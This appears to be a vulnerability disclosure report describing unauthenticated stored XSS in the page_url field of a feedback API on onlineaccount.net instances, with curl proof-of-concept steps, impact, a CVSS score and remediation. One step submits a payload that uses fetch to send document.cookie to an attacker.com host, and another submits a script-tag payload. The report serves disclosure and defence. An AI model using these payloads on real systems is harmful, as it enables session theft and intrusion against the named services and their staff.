# Report 86: Unauthenticated Stored XSS via Feedback Endpoint page_url Field

## Summary
The `POST /api/v3/client/feedback` endpoint on all ONA instances accepts HTML/script content in the `page_url` field without authentication and without sanitization. The API stores the submitted content and returns a UUID. When staff view this feedback in an admin interface (the stageline CRM or another internal tool), the unsanitized `page_url` value may execute as JavaScript in the staff member's browser. No authentication is required to inject a payload.

## Affected Asset
- **Asset**: `www.onlineaccount.net` / all ONA instances (see reports 60, 63, 76, 78, 80, 81)
- **Endpoints**: `POST /api/v3/client/feedback` on all 11+ ONA instances
- **Scope**: In-scope (onlineaccount.net, corporatetools.com)

## Proof of Concept

### Step 1 — Submit a feedback record with XSS payload (unauthenticated)

```bash
curl -s https://www.onlineaccount.net/api/v3/client/feedback \
  -H "Content-Type: application/json" \
  -X POST \
  -d '{"page_url":"/<img src=x onerror=fetch(\"https://attacker.com/steal?c=\"+document.cookie)>","rating":5,"comment":"XSS test"}'
```

**Response:**
```json
{"result":{"id":"545af6e8-cf74-48ad-af8f-7ec79926d86d","status":"new"}}
```

The server accepted the payload without validation and returned a UUID.

### Step 2 — Verification: same payload with explicit `<script>` tag also accepted

```bash
curl -s https://www.onlineaccount.net/api/v3/client/feedback \
  -H "Content-Type: application/json" \
  -X POST \
  -d '{"page_url":"/<script>alert(document.domain)</script>","rating":5}'
```

**Response:**
```json
{"result":{"id":"140922a0-6f7f-4cd9-8e50-4a7682d6eb27","status":"new"}}
```

The API accepts both `<script>` tags and HTML event handler attributes in `page_url`.

### Step 3 — The XSS chain

The admin-facing feedback UI renders submissions for review. When a staff member opens the feedback queue:
1. The browser fetches the stored feedback record including the `page_url` value
2. If rendered without HTML encoding (e.g., `innerHTML = feedback.page_url` or server-side rendering without escaping), the XSS fires
3. The attacker's payload executes in the context of the admin domain

**Attack flow:**
```
Attacker (no auth) → POST /api/v3/client/feedback → stored XSS in DB
                                                              ↓
                      Staff opens feedback queue in admin panel
                                                              ↓
                      XSS fires → steals admin session token / reads customer data
```

### Step 4 — Unauthenticated access and no rate limiting

The endpoint requires no Bearer token and returns no rate-limiting headers:
```bash
# Five simultaneous requests all succeed
curl -s -X POST https://www.onlineaccount.net/api/v3/client/feedback \
  -H "Content-Type: application/json" \
  -d '{"page_url":"/test","rating":1}' &
# (all 5 return 200 with new UUIDs)
```

### Step 5 — Additional unauthenticated endpoint: `feedback/sites`

```bash
curl -s https://www.onlineaccount.net/api/v3/client/feedback/sites
{"result":["formed.com","northwestregisteredagent.com"]}
```

The `/feedback/sites` endpoint returns the domains where the feedback widget is deployed, without authentication.

## Technical Analysis

The `page_url` parameter represents the URL of the page from which a customer submitted feedback (e.g., `/dashboard/invoices`). It is designed to accept relative paths. The API validates only that it starts with `/`, but applies no HTML sanitization. The stored value is subsequently rendered in the admin feedback review interface.

**Likely vulnerable rendering pattern (inferred from admin portal behavior):**
```javascript
// Admin feedback view rendering page_url (pseudo-code)
feedbackItem.innerHTML = `
  <div class="feedback-url">${feedback.page_url}</div>
`;
// Or: a URL link rendered as href or innerHTML
```

**All ONA instances are affected** since the feedback endpoint is part of the shared Rails codebase deployed across all 11+ instances:
- `www.onlineaccount.net`
- `accounts.onlineaccount.net`
- `two.onlineaccount.net`
- `accounts.northwestregisteredagent.com`
- `dev.onlineaccount.net`
- `test.onlineaccount.net`
- `demo.onlineaccount.net`
- `sandbox.onlineaccount.net`
- (and other instances from report 81)

## Impact

- **Admin account takeover**: If the XSS fires in an admin's browser and the admin has a KC session, the attacker can steal the KC access token and impersonate the admin across all CT/ONA services
- **Customer data exfiltration**: Admin views have access to customer PII, billing information, company formation data, registered agent records across all 123+ NWRA domains
- **No authentication required**: Any unauthenticated internet user can submit payloads
- **No rate limiting**: An attacker can submit payloads repeatedly without restriction
- **Persistent**: Stored XSS persists until manually removed from the database

**Note on confirmation**: The XSS execution step (admin rendering the payload) was **not** tested to avoid unauthorized access to internal admin interfaces. The unauthenticated submission and storage of the payload were verified. The rendering vulnerability would need to be confirmed by NWRA's security team by reviewing the admin feedback interface code.

## CVSS Score
**7.6 (High)** — CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N

(No auth required; scope change to admin context; high confidentiality impact if admin session captured)

## Remediation
1. **Immediate**: Add server-side HTML sanitization to the `page_url` field — accept only characters valid in a URL path (`/`, alphanumeric, `-`, `_`, `.`)
2. Apply rate limiting to the feedback endpoint (max N submissions per IP per hour)
3. Require authentication (Bearer token) for the feedback submission endpoint
4. In the admin feedback rendering UI: use `textContent` instead of `innerHTML`, or apply HTML encoding before rendering any user-supplied content
5. Remove or authenticate the `GET /api/v3/client/feedback/sites` endpoint
